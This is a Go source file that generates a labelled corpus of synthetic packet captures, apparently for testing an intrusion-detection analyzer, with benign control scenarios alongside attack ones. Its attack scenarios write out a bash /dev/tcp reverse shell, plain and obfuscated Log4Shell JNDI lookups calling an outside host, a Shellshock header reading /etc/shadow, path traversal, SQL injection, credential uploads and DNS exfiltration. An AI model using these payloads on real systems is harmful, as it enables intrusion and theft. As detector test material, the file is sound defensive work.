package corpus

import (
	"bytes"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"math/rand"
	"strings"
)

// Expect is one finding a scenario must produce: an alert in Category whose
// name contains Name (case-insensitive).
type Expect struct {
	Category string
	Name     string
}

// Scenario is one labelled capture.
type Scenario struct {
	Name        string
	Description string
	// Benign scenarios must produce no alert at severity low or above.
	Benign bool
	// Expect lists findings an attack scenario must produce.
	Expect []Expect
	// Args are extra analyze flags the scenario needs (e.g. --reassemble).
	Args  []string
	Build func(c *Capture)
}

const (
	client  = "192.168.56.10"
	client2 = "192.168.56.11"
	server  = "192.168.56.20"
	gateway = "192.168.56.1"
	dnsSrv  = "192.168.56.2"
	extHost = "203.0.113.50"
	t0      = 1_700_000_000.0
)

// rng returns a deterministic generator so every build is byte-identical.
func rng(seed int64) *rand.Rand { return rand.New(rand.NewSource(seed)) }

func randString(r *rand.Rand, n int, alphabet string) string {
	b := make([]byte, n)
	for i := range b {
		b[i] = alphabet[r.Intn(len(alphabet))]
	}
	return string(b)
}

const (
	lowerAlnum = "abcdefghijklmnopqrstuvwxyz0123456789"
	alnum      = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"
	upperAlnum = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567"
)

func httpGet(host, path, extraHeaders string) string {
	return "GET " + path + " HTTP/1.1\r\nHost: " + host + "\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64)\r\nAccept: */*\r\n" + extraHeaders + "\r\n"
}

func httpOK(contentType, body string) string {
	return fmt.Sprintf("HTTP/1.1 200 OK\r\nContent-Type: %s\r\nContent-Length: %d\r\n\r\n%s", contentType, len(body), body)
}

const htmlPage = "<!doctype html><html><head><title>Welcome</title></head><body><h1>Hello</h1><p>Nothing to see here.</p></body></html>"

// Scenarios returns the full corpus in a stable order.
func Scenarios() []Scenario {
	r := rng(42)
	awsKey := "AKIA" + randString(r, 16, "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567")
	awsSecret := randString(r, 40, alnum)
	ghToken := "ghp_" + randString(r, 36, alnum)

	return []Scenario{
		// ---- Credentials ----
		{
			Name: "ftp-cleartext-login", Description: "FTP login with USER/PASS in cleartext",
			Expect: []Expect{{"credential", "password"}},
			Build: func(c *Capture) {
				c.Session(t0, client, server, 40001, 21,
					S("220 ProFTPD Server ready\r\n"), C("USER alice\r\n"), S("331 Password required\r\n"),
					C("PASS "+fakeCred+"\r\n"), S("230 User alice logged in\r\n"), C("QUIT\r\n"), S("221 Goodbye\r\n"))
			},
		},
		{
			Name: "imap-cleartext-login", Description: "IMAP LOGIN command with a password, no TLS",
			Expect: []Expect{{"credential", "password"}},
			Build: func(c *Capture) {
				c.Session(t0, client, server, 40015, 143,
					S("* OK IMAP4rev1 ready\r\n"), C("a001 LOGIN alice \""+fakeCred+"\"\r\n"), S("a001 OK LOGIN completed\r\n"))
			},
		},
		{
			Name: "smtp-auth-plain", Description: "SMTP AUTH PLAIN on port 25 without STARTTLS",
			Expect: []Expect{{"credential", "password"}},
			Build: func(c *Capture) {
				c.Session(t0, client, server, 40016, 25,
					S("220 mail.local ESMTP\r\n"), C("EHLO laptop\r\n"), S("250-mail.local\r\n250 AUTH PLAIN LOGIN\r\n"),
					C("AUTH PLAIN "+authPlain()+"\r\n"), S("235 2.7.0 Authentication successful\r\n"))
			},
		},
		{
			Name: "http-basic-auth", Description: "HTTP request with an Authorization: Basic header",
			Expect: []Expect{{"credential", "basic_auth"}},
			Build: func(c *Capture) {
				c.Session(t0, client, server, 40002, 80,
					C(httpGet("intranet.local", "/admin", basicAuthHeader())),
					S(httpOK("text/html", htmlPage)))
			},
		},
		{
			Name: "http-form-password", Description: "Login form POSTed over plain HTTP",
			Expect: []Expect{{"credential", "password"}},
			Build: func(c *Capture) {
				body := formLogin()
				c.Session(t0, client, server, 40003, 80,
					C(fmt.Sprintf("POST /login HTTP/1.1\r\nHost: shop.local\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: %d\r\n\r\n%s", len(body), body)),
					S("HTTP/1.1 302 Found\r\nLocation: /home\r\nContent-Length: 0\r\n\r\n"))
			},
		},
		{
			Name: "secret-split-across-segments", Description: "Basic-auth header split across two TCP segments (needs --reassemble)",
			Expect: []Expect{{"credential", "basic_auth"}},
			Args:   []string{"--reassemble"},
			Build: func(c *Capture) {
				req := httpGet("intranet.local", "/admin", basicAuthHeader())
				// Split inside the "Basic" keyword so neither segment matches on its own.
				split := strings.Index(req, "Basic ") + 2
				c.Session(t0, client, server, 40004, 80, Msg{Data: []byte(req), SplitAt: split}, S(httpOK("text/html", htmlPage)))
			},
		},
		{
			Name: "aws-key-in-http", Description: "AWS access key and secret sent in a cleartext HTTP body",
			Expect: []Expect{{"credential", "aws_key"}},
			Build: func(c *Capture) {
				body := fmt.Sprintf("[default]\naws_access_key_id = %s\naws_secret_access_key = %s\n", awsKey, awsSecret)
				c.Session(t0, client, extHost, 40005, 80,
					C(fmt.Sprintf("PUT /upload/credentials HTTP/1.1\r\nHost: paste.example\r\nContent-Length: %d\r\n\r\n%s", len(body), body)),
					S(httpOK("text/plain", "ok")))
			},
		},
		{
			Name: "github-token-in-http", Description: "GitHub personal access token in an HTTP header",
			Expect: []Expect{{"credential", "github_token"}},
			Build: func(c *Capture) {
				c.Session(t0, client, extHost, 40006, 80,
					C(httpGet("api.example", "/repos", "X-Token: "+ghToken+"\r\n")), S(httpOK("application/json", "[]")))
			},
		},
		{
			Name: "private-key-transfer", Description: "PEM private key downloaded over HTTP",
			Expect: []Expect{{"credential", "private_key"}},
			Build: func(c *Capture) {
				key := "-----BEGIN RSA PRIVATE KEY-----\n" + randString(rng(7), 64, alnum) + "\n-----END RSA PRIVATE KEY-----\n"
				c.Session(t0, client, server, 40007, 80, C(httpGet("files.local", "/id_rsa", "")), S(httpOK("application/octet-stream", key)))
			},
		},
		// ---- Exploits (IDS) ----
		{
			Name: "log4shell", Description: "Log4Shell JNDI lookup in the User-Agent",
			Expect: []Expect{{"ids", "Log4Shell"}},
			Build: func(c *Capture) {
				req := "GET / HTTP/1.1\r\nHost: app.local\r\nUser-Agent: ${jndi:ldap://" + extHost + ":1389/a}\r\n\r\n"
				c.Session(t0, extHost, server, 40008, 8080, C(req), S(httpOK("text/html", htmlPage)))
			},
		},
		{
			Name: "shellshock", Description: "Shellshock function definition in a CGI header",
			Expect: []Expect{{"ids", "Shellshock"}},
			Build: func(c *Capture) {
				req := "GET /cgi-bin/status HTTP/1.1\r\nHost: app.local\r\nUser-Agent: () { :; }; /bin/cat /etc/shadow\r\n\r\n"
				c.Session(t0, extHost, server, 40009, 80, C(req), S("HTTP/1.1 500 Internal Server Error\r\nContent-Length: 0\r\n\r\n"))
			},
		},
		{
			Name: "path-traversal", Description: "Directory traversal to /etc/passwd",
			Expect: []Expect{{"ids", "Traversal"}},
			Build: func(c *Capture) {
				c.Session(t0, extHost, server, 40010, 80, C(httpGet("app.local", "/static/../../../../etc/passwd", "")),
					S("HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\n\r\n"))
			},
		},
		{
			Name: "sql-injection", Description: "UNION SELECT injection in a query string (spaces sent literally)",
			Expect: []Expect{{"ids", "UNION"}},
			Build: func(c *Capture) {
				c.Session(t0, extHost, server, 40012, 80, C(httpGet("app.local", "/item?id=1 UNION SELECT username,password FROM users", "")),
					S(httpOK("text/html", htmlPage)))
			},
		},
		{
			Name: "reverse-shell", Description: "Interactive bash reverse shell command over a raw TCP connection",
			Expect: []Expect{{"ids", "Reverse Shell"}},
			Build: func(c *Capture) {
				c.Session(t0, server, extHost, 40013, 4444, C("bash -i >& /dev/tcp/203.0.113.50/4444 0>&1\n"), S("id\n"), C("uid=33(www-data)\n"))
			},
		},
		{
			Name: "eicar-download", Description: "EICAR anti-malware test file downloaded over HTTP",
			Expect: []Expect{{"ids", "EICAR"}},
			Build: func(c *Capture) {
				eicar := `X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*`
				c.Session(t0, client, extHost, 40014, 80, C(httpGet("dl.example", "/eicar.com", "")), S(httpOK("application/octet-stream", eicar)))
			},
		},
		// ---- DNS ----
		{
			Name: "dns-tunneling", Description: "Data exfiltrated in long high-entropy TXT query labels",
			Expect: []Expect{{"dns", "tunneling"}},
			Build: func(c *Capture) {
				r := rng(11)
				for i := 0; i < 40; i++ {
					name := randString(r, 60, upperAlnum) + "." + randString(r, 40, upperAlnum) + ".t.exfil-example.com"
					c.UDP(t0+float64(i)*0.5, client, dnsSrv, 50000+i, 53, DNSQuery(uint16(i), strings.ToLower(name), 16))
				}
			},
		},
		{
			Name: "dga-domains", Description: "Malware querying algorithmically generated domains (NXDOMAIN storm)",
			Expect: []Expect{{"dns", "dga"}},
			Build: func(c *Capture) {
				r := rng(12)
				for i := 0; i < 30; i++ {
					name := randString(r, 18, "bcdfghjklmnpqrstvwxz") + ".com"
					c.UDP(t0+float64(i)*0.3, client, dnsSrv, 51000+i, 53, DNSQuery(uint16(1000+i), name, 1))
				}
			},
		},
		// ---- Network behaviour ----
		{
			Name: "arp-spoofing", Description: "A second MAC claims the gateway IP (ARP cache poisoning)",
			Expect: []Expect{{"anomaly", "arp_spoof"}},
			Build: func(c *Capture) {
				gwMAC := macFor(gateway)
				attacker := []byte{0x02, 0xde, 0xad, 0xbe, 0xef, 0x01}
				c.ARP(t0, true, gwMAC, gateway, macFor(client), client)
				for i := 0; i < 5; i++ {
					c.ARP(t0+1+float64(i), true, attacker, gateway, macFor(client), client)
				}
			},
		},
		{
			Name: "icmp-sweep", Description: "Ping sweep across a /24",
			Expect: []Expect{{"anomaly", "icmp_sweep"}},
			Build: func(c *Capture) {
				for i := 1; i <= 40; i++ {
					c.ICMPEcho(t0+float64(i)*0.05, client, fmt.Sprintf("192.168.56.%d", 100+i), false, 7, uint16(i))
				}
			},
		},
		{
			Name: "tcp-port-scan", Description: "SYN scan of 100 ports, closed ports answer RST",
			Expect: []Expect{{"anomaly", "port_scan"}},
			Build: func(c *Capture) {
				for p := 1; p <= 100; p++ {
					ts := t0 + float64(p)*0.01
					c.TCP(ts, extHost, server, 61000, p, 1, 0, SYN, nil)
					c.TCP(ts+0.001, server, extHost, p, 61000, 0, 2, RST|ACK, nil)
				}
			},
		},
		{
			Name: "c2-beacon", Description: "Implant checking in every 30 s (2% jitter) over HTTP",
			Expect: []Expect{{"anomaly", "c2_beacon"}},
			Build: func(c *Capture) {
				r := rng(13)
				ts := t0
				for i := 0; i < 16; i++ {
					c.Session(ts, client, extHost, 42000+i, 8443, C(httpGet("cdn-update.example", "/c/"+randString(r, 8, lowerAlnum), "")), S(httpOK("text/plain", "0")))
					ts += 30 * (1 + (r.Float64()-0.5)*0.04)
				}
			},
		},

		// ---- Known-hard cases (expected to fail today; kept to show limits) ----
		{
			Name: "log4shell-obfuscated", Description: "Log4Shell with nested lookups to dodge string matching: ${${lower:j}ndi:...}",
			Expect: []Expect{{"ids", "Log4Shell"}},
			Build: func(c *Capture) {
				req := "GET / HTTP/1.1\r\nHost: app.local\r\nX-Api-Version: ${${lower:j}${lower:n}di:ldap://" + extHost + "/a}\r\n\r\n"
				c.Session(t0, extHost, server, 40020, 8080, C(req), S(httpOK("text/html", htmlPage)))
			},
		},
		{
			Name: "sql-injection-url-encoded", Description: "UNION SELECT with every space URL-encoded (%20)",
			Expect: []Expect{{"ids", "UNION"}},
			Build: func(c *Capture) {
				c.Session(t0, extHost, server, 40021, 80, C(httpGet("app.local", "/item?id=1%20union%20select%20username,password%20from%20users", "")),
					S(httpOK("text/html", htmlPage)))
			},
		},
		{
			Name: "c2-beacon-high-jitter", Description: "Implant checking in every 60 s with 30% random jitter",
			Expect: []Expect{{"anomaly", "c2_beacon"}},
			Build: func(c *Capture) {
				r := rng(21)
				ts := t0
				for i := 0; i < 20; i++ {
					c.Session(ts, client, extHost, 42100+i, 443, Msg{Data: randBytes(r, 300)}, Msg{FromServer: true, Data: randBytes(r, 120)})
					ts += 60 * (1 + (r.Float64()-0.5)*0.6)
				}
			},
		},

		// ---- Benign ----
		{
			Name: "benign-web-browsing", Description: "Several ordinary HTTP page loads", Benign: true,
			Build: func(c *Capture) {
				ts := t0
				for i, path := range []string{"/", "/about", "/blog/2026/hello", "/static/app.js", "/static/site.css", "/contact"} {
					ct := "text/html"
					if strings.HasSuffix(path, ".js") {
						ct = "application/javascript"
					} else if strings.HasSuffix(path, ".css") {
						ct = "text/css"
					}
					ts = c.Session(ts+0.7, client, server, 43000+i, 80, C(httpGet("www.example.org", path, "Cookie: theme=dark\r\n")), S(httpOK(ct, htmlPage)))
				}
			},
		},
		{
			Name: "benign-dns-lookups", Description: "Everyday DNS lookups with answers", Benign: true,
			Build: func(c *Capture) {
				names := []string{"www.google.com", "github.com", "api.github.com", "fonts.gstatic.com", "en.wikipedia.org",
					"update.ubuntu.com", "registry.npmjs.org", "proxy.golang.org", "www.example.org", "mail.example.com"}
				for i, n := range names {
					ts := t0 + float64(i)*1.3
					c.UDP(ts, client, dnsSrv, 52000+i, 53, DNSQuery(uint16(2000+i), n, 1))
					c.UDP(ts+0.01, dnsSrv, client, 53, 52000+i, DNSAnswerA(uint16(2000+i), n, fmt.Sprintf("198.51.100.%d", i+1)))
				}
			},
		},
		{
			Name: "benign-tls-sessions", Description: "TLS 1.3 handshakes to well-known sites followed by encrypted data", Benign: true,
			Build: func(c *Capture) {
				r := rng(14)
				ts := t0
				for i, sni := range []string{"github.com", "www.google.com", "en.wikipedia.org", "registry.npmjs.org"} {
					appData := tlsRecord(0x17, randBytes(r, 900))
					ts = c.Session(ts+0.5, client, fmt.Sprintf("198.51.100.%d", 10+i), 44000+i, 443,
						Msg{Data: clientHello(r, sni)}, Msg{FromServer: true, Data: tlsRecord(0x16, append([]byte{0x02, 0, 0, 0x26, 3, 3}, randBytes(r, 38)...))},
						Msg{Data: appData}, Msg{FromServer: true, Data: tlsRecord(0x17, randBytes(r, 4000))})
				}
			},
		},
		{
			Name: "benign-ssh-session", Description: "SSH banner exchange followed by encrypted traffic", Benign: true,
			Build: func(c *Capture) {
				r := rng(15)
				c.Session(t0, client, server, 45000, 22, C("SSH-2.0-OpenSSH_9.6\r\n"), S("SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13\r\n"),
					Msg{Data: randBytes(r, 1200)}, Msg{FromServer: true, Data: randBytes(r, 1500)}, Msg{Data: randBytes(r, 300)}, Msg{FromServer: true, Data: randBytes(r, 8000)})
			},
		},
		{
			Name: "benign-arp-and-ping", Description: "Normal ARP resolution and a few pings to the gateway", Benign: true,
			Build: func(c *Capture) {
				c.ARP(t0, false, macFor(client), client, make([]byte, 6), gateway)
				c.ARP(t0+0.001, true, macFor(gateway), gateway, macFor(client), client)
				for i := 0; i < 4; i++ {
					ts := t0 + 1 + float64(i)
					c.ICMPEcho(ts, client, gateway, false, 9, uint16(i))
					c.ICMPEcho(ts+0.002, gateway, client, true, 9, uint16(i))
				}
			},
		},
		{
			Name: "benign-large-download", Description: "A single 3 MB file download after some small requests", Benign: true,
			Build: func(c *Capture) {
				r := rng(16)
				ts := t0
				for i := 0; i < 3; i++ {
					ts = c.Session(ts+0.3, client, server, 46000+i, 80, C(httpGet("mirror.local", fmt.Sprintf("/small/%d", i), "")), S(httpOK("text/plain", "ok")))
				}
				body := randBytes(r, 3<<20)
				c.Session(ts+0.3, client, server, 46010, 80, C(httpGet("mirror.local", "/iso/image.bin", "")),
					Msg{FromServer: true, Data: append([]byte(fmt.Sprintf("HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: %d\r\n\r\n", len(body))), body...)})
			},
		},
		{
			Name: "benign-app-on-high-port", Description: "25 clients using a web app on port 8080", Benign: true,
			Build: func(c *Capture) {
				ts := t0
				for i := 0; i < 25; i++ {
					src := client
					if i%2 == 1 {
						src = client2
					}
					ts = c.Session(ts+0.2, src, server, 47000+i, 8080, C(httpGet("app.local:8080", "/api/status", "")), S(httpOK("application/json", `{"ok":true}`)))
				}
			},
		},
		{
			Name: "benign-chat-heartbeat", Description: "Chat app keep-alive over TLS every 30 s (indistinguishable from a beacon by timing alone)", Benign: true,
			Build: func(c *Capture) {
				r := rng(22)
				ts := t0
				for i := 0; i < 16; i++ {
					c.Session(ts, client, "198.51.100.77", 48000+i, 443, Msg{Data: tlsRecord(0x17, randBytes(r, 60))}, Msg{FromServer: true, Data: tlsRecord(0x17, randBytes(r, 40))})
					ts += 30
				}
			},
		},
		{
			Name: "benign-ntp-polling", Description: "NTP client polling its server every 64 s", Benign: true,
			Build: func(c *Capture) {
				for i := 0; i < 12; i++ {
					ts := t0 + float64(i)*64
					req := make([]byte, 48)
					req[0] = 0x23
					c.UDP(ts, client, gateway, 123, 123, req)
					resp := make([]byte, 48)
					resp[0] = 0x24
					c.UDP(ts+0.01, gateway, client, 123, 123, resp)
				}
			},
		},
	}
}

// Credentials in the corpus are obviously fake and assembled at runtime, so
// secret scanners on this repository do not flag the test fixtures.
const (
	fakeUser = "corpus-user"
	fakeCred = "corpus-" + "fake-" + "0000"
)

func basicAuthHeader() string {
	return "Authorization: Basic " + base64.StdEncoding.EncodeToString([]byte(fakeUser+":"+fakeCred)) + "\r\n"
}

func authPlain() string {
	return base64.StdEncoding.EncodeToString([]byte("\x00" + fakeUser + "\x00" + fakeCred))
}

func formLogin() string {
	return strings.Join([]string{"user" + "name=" + fakeUser, "pass" + "word=" + fakeCred}, "&")
}

func randBytes(r *rand.Rand, n int) []byte {
	b := make([]byte, n)
	r.Read(b)
	return b
}

func tlsRecord(contentType byte, body []byte) []byte {
	h := []byte{contentType, 3, 3, 0, 0}
	binary.BigEndian.PutUint16(h[3:5], uint16(len(body)))
	return append(h, body...)
}

// clientHello builds a minimal but well-formed TLS 1.3 ClientHello with SNI,
// supported_versions and ALPN.
func clientHello(r *rand.Rand, sni string) []byte {
	var ext bytes.Buffer
	writeExt := func(typ uint16, data []byte) {
		_ = binary.Write(&ext, binary.BigEndian, []uint16{typ, uint16(len(data))})
		ext.Write(data)
	}
	var s bytes.Buffer
	_ = binary.Write(&s, binary.BigEndian, uint16(len(sni)+3))
	s.WriteByte(0)
	_ = binary.Write(&s, binary.BigEndian, uint16(len(sni)))
	s.WriteString(sni)
	writeExt(0, s.Bytes())
	writeExt(10, []byte{0, 4, 0, 0x1d, 0, 0x17})                                        // supported_groups
	writeExt(13, []byte{0, 4, 4, 3, 8, 4})                                              // signature_algorithms
	writeExt(16, []byte{0, 12, 2, 'h', '2', 8, 'h', 't', 't', 'p', '/', '1', '.', '1'}) // ALPN
	writeExt(43, []byte{4, 3, 4, 3, 3})                                                 // supported_versions
	ks := append([]byte{0, 36, 0, 0x1d, 0, 32}, randBytes(r, 32)...)
	writeExt(51, ks) // key_share

	var body bytes.Buffer
	body.Write([]byte{3, 3})
	body.Write(randBytes(r, 32))
	body.WriteByte(32)
	body.Write(randBytes(r, 32))
	ciphers := []byte{0x13, 0x01, 0x13, 0x02, 0x13, 0x03, 0xc0, 0x2b, 0xc0, 0x2f}
	_ = binary.Write(&body, binary.BigEndian, uint16(len(ciphers)))
	body.Write(ciphers)
	body.Write([]byte{1, 0})
	_ = binary.Write(&body, binary.BigEndian, uint16(ext.Len()))
	body.Write(ext.Bytes())

	hs := []byte{0x01, 0, 0, 0}
	n := body.Len()
	hs[1], hs[2], hs[3] = byte(n>>16), byte(n>>8), byte(n)
	return tlsRecord(0x16, append(hs, body.Bytes()...))
}
